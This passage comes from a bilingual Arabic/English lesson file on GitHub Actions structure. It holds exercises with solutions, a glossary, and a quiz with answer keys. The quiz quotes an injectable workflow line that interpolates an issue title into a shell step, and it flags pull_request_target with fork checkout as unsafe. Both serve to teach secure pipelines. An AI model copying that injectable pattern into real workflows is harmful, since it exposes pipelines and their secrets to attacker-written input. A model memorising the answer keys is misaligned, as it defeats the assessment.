          en: [
            "needs updated to include all three jobs.",
            "A dependency audit command failing on high vulnerabilities.",
          ],
        },
        hint: {
          ar: "npm audit --audit-level=high يفشل عند العالي فأعلى.",
          en: "npm audit --audit-level=high fails on high and above.",
        },
        solution: {
          language: "yaml",
          code: "  audit:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 22, cache: npm }\n      - run: npm ci && npm audit --audit-level=high\n  build:\n    needs: [check, test, audit]",
          explanation: {
            ar: "التدقيق مستقل فيعمل بالتوازي، والبناء بوابة تنتظر الجميع.",
            en: "Audit is independent so it parallels; build is a gate waiting for all.",
          },
        },
      },
      {
        title: {
          ar: "تمرين: شخّص تشغيلًا لم يبدأ",
          en: "Exercise: diagnose a run that never started",
        },
        prompt: {
          ar: "دفعت ملف سير عمل جديدًا ولم يظهر أي تشغيل. اذكر ثلاثة أسباب محتملة وفحصًا لكلٍّ منها بالترتيب من الأرجح.",
          en: "You pushed a new workflow file and no run appeared. Give three likely causes and a check for each, ordered by likelihood.",
        },
        requirements: {
          ar: [
            "سبب مسار أو اسم ملف، وسبب صياغة، وسبب حدث.",
            "أداة فحص محلية قبل الدفع التالي.",
          ],
          en: [
            "One path/filename cause, one syntax cause, one event cause.",
            "A local checking tool before the next push.",
          ],
        },
        hint: {
          ar: "المسار الصحيح ‎.github/workflows/*.yml‎ على الفرع المدفوع.",
          en: "The correct path is .github/workflows/*.yml on the pushed branch.",
        },
        solution: {
          language: "text",
          code: "1) الملف خارج .github/workflows أو بامتداد خاطئ → تحقق من المسار.\n2) خطأ YAML يمنع التحليل → actionlint محليًا وتبويب Actions يعرض الخطأ.\n3) الحدث لا يطابق الدفعة (فرع/مسارات) → راجع on وفلاتر branches/paths.",
          explanation: {
            ar: "التشخيص من الخارج للداخل: مسار ثم صياغة ثم منطق حدث.",
            en: "Diagnose outside-in: path, then syntax, then event logic.",
          },
        },
      },
    ],
    takeawaysAr: [
      "سير العمل حدث ووظائف متوازية أو متسلسلة وخطوات على مشغّل نظيف.",
      "needs يرسم بوابات الاعتماد؛ التوازي للمستقل فقط.",
      "البيانات غير الموثوقة عبر env مقتبسة، أبدًا داخل run.",
      "إلغاء المتقادم لـCI فقط؛ النشر لا يُلغى منتصف كتابة حالة.",
      "ملف الخط كود إنتاجي: مراجعة وفحص صياغة وتثبيت إجراءات.",
    ],
    takeawaysEn: [
      "A workflow is an event, parallel or sequential jobs, and steps on a clean runner.",
      "needs draws dependency gates; parallelism only for the independent.",
      "Untrusted data via quoted env, never inside run.",
      "Cancel stale CI only; never cancel a deploy mid-state-write.",
      "The pipeline file is production code: review, lint, and pinned actions.",
    ],
    glossary: [
      {
        term: "Workflow",
        definition: {
          ar: "سير عمل: ملف YAML يعرّف أحداثًا ووظائف وخطوات.",
          en: "YAML file defining events, jobs, and steps.",
        },
      },
      {
        term: "Runner",
        definition: {
          ar: "مشغّل: آلة نظيفة تنفذ وظيفة واحدة ثم تموت.",
          en: "Clean machine executing one job then destroyed.",
        },
      },
      {
        term: "Action",
        definition: {
          ar: "إجراء: مكوّن جاهز قابل لإعادة الاستخدام داخل خطوة.",
          en: "Reusable ready-made component inside a step.",
        },
      },
      {
        term: "Context",
        definition: {
          ar: "سياق: بيانات التشغيل المتاحة بتعبيرات ${{ }}.",
          en: "Run data available via ${{ }} expressions.",
        },
      },
      {
        term: "Concurrency",
        definition: {
          ar: "تزامن: قواعد إلغاء أو انتظار تشغيلات متداخلة.",
          en: "Rules cancelling or queueing overlapping runs.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: "# Sanad Academy — GitHub Actions anatomy (summary)\n# on: event → jobs (parallel, needs = gates) → steps (uses/run)\n# runner = clean VM per job · untrusted data via env, quoted\n# pin actions, set timeouts, cancel stale CI only",
    quiz: [
      {
        questionAr: "وظيفتان بلا needs بينهما. كيف تعملان افتراضيًا؟",
        questionEn:
          "Two jobs with no needs between them. How do they run by default?",
        optionsAr: [
          "بالتسلسل بحسب ترتيب الملف",
          "الثانية فقط تعمل",
          "بالتوازي على مشغّلين منفصلين",
          "على نفس المشغّل بالتناوب",
        ],
        optionsEn: [
          "Sequentially in file order",
          "Only the second runs",
          "In parallel on separate runners",
          "Alternating on the same runner",
        ],
        answer: 2,
        explanationAr:
          "الافتراضي توازٍ كامل؛ needs وحده يفرض الانتظار والاعتماد.",
        explanationEn:
          "Parallel is the default; only needs imposes waiting and dependency.",
      },
      {
        questionAr: 'أين الخطر في run: echo "${{ github.event.issue.title }}"؟',
        questionEn:
          'Where is the danger in run: echo "${{ github.event.issue.title }}"?',
        optionsAr: [
          "لا خطر؛ echo آمن دائمًا",
          "العنوان قد يكون طويلًا فيبطئ الخط",
          "echo لا يدعم العربية",
          "عنوان يكتبه مهاجم قد يحتوي أمر صدفة فيُنفَّذ بصلاحيات الخط",
        ],
        optionsEn: [
          "No danger; echo is always safe",
          "The title may be long and slow the pipeline",
          "echo does not support Arabic",
          "An attacker-written title may contain a shell command executed with pipeline privileges",
        ],
        answer: 3,
        explanationAr:
          "لصق بيانات غير موثوقة داخل run حقن أوامر؛ مرّرها عبر env مقتبسة.",
        explanationEn:
          "Pasting untrusted data into run is command injection; pass it via quoted env.",
      },
      {
        questionAr: "لماذا لا نفعّل cancel-in-progress على وظيفة نشر الإنتاج؟",
        questionEn:
          "Why not enable cancel-in-progress on a production deploy job?",
        optionsAr: [
          "إلغاء نشر بدأ كتابة حالة قد يترك النظام نصف محدّث",
          "لأنه يبطئ النشر",
          "لأن الإنتاج لا يدعم التزامن",
          "لأنه يلغي الفحوص أيضًا",
        ],
        optionsEn: [
          "Cancelling a deploy that started writing state may leave the system half-updated",
          "It slows deployment",
          "Production does not support concurrency",
          "It also cancels checks",
        ],
        answer: 0,
        explanationAr:
          "CI قابل للإلغاء لأنه بلا حالة؛ النشر يكتب حالة فيجب أن يكمل أو يتراجع بأمان.",
        explanationEn:
          "CI is cancellable because it is stateless; deployment writes state and must finish or roll back safely.",
      },
      {
        questionAr: "طلب شوكات خارجي يحتاج فحوصًا. الحدث الآمن الافتراضي؟",
        questionEn: "An external fork PR needs checks. The safe default event?",
        optionsAr: [
          "pull_request_target مع checkout لشيفرة الطلب",
          "pull_request بلا أسرار للشوكات",
          "push على main مباشرة",
          "workflow_dispatch بيد المساهم الخارجي",
        ],
        optionsEn: [
          "pull_request_target with PR code checkout",
          "pull_request with no secrets for forks",
          "Direct push to main",
          "workflow_dispatch by the outside contributor",
        ],
        answer: 1,
        explanationAr:
          "pull_request يعزل شيفرة الشوكات عن الأسرار؛ pull_request_target يعكس ذلك خطيرًا.",
        explanationEn:
          "pull_request isolates fork code from secrets; pull_request_target dangerously reverses that.",
      },
    ],
  },
];
